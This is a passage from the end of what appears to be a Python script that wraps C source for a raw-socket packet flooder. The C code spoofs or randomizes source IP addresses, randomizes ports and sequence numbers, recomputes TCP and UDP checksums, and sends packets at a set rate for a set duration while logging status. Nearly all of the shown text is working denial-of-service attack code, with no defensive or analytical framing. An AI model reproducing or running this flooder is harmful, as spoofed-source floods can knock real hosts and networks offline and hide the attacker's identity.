    t0 = now_s();
    next_report = t0 + 1.0;
    while (g_run && (duration == 0 || now_s() - t0 < duration)) {
        int k;
        for (k = 0; k < batch; k++) {
            uint32_t s = src ? src : rand_src();
            ip->saddr = s;
            ip->id = htons((uint16_t)(xr() & 0xffff));
            ip->check = 0;
            ip->check = fold(sum16(ip, 20, 0));

            if (is_udp) {
                struct udphdr *uh = (struct udphdr *)(pkt + 20);
                uh->source = htons((uint16_t)(1024 + xr() % 64511));
            } else {
                struct tcphdr *th = (struct tcphdr *)(pkt + 20);
                struct { uint32_t s, d; uint8_t z, p; uint16_t l; } ph = {0};
                uint32_t csum;
                th->source = htons((uint16_t)(1024 + xr() % 64511));
                th->seq = htonl(xr());
                th->check = 0;
                ph.s = s; ph.d = ip->daddr; ph.p = IPPROTO_TCP; ph.l = htons(20);
                csum = sum16(&ph, 12, 0);
                th->check = fold(sum16(th, 20, csum));
            }
            if (sendto(rawfd, pkt, hdr_len, 0,
                       (struct sockaddr *)&dst, sizeof(dst)) >= 0)
                sent++;
        }
        /* Pacing: ngu bu neu gui nhanh hon pps, toi da 0.1s/lan */
        {
            double expected = (double)sent / (double)pps;
            double actual = now_s() - t0;
            if (actual < expected) {
                double d = expected - actual;
                if (d > 0.1) d = 0.1;
                if (d > 0) usleep((useconds_t)(d * 1e6));
            }
        }
        if (now_s() >= next_report) {
            write_status(status, sent, now_s() - t0, 1, pps, flood);
            next_report = now_s() + 1.0;
        }
    }

    close(rawfd);
    write_status(status, sent, now_s() - t0, 0, pps, flood);
    printf("done sent=%lu\n", sent);
    return 0;
}
'''


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        raise SystemExit(130)
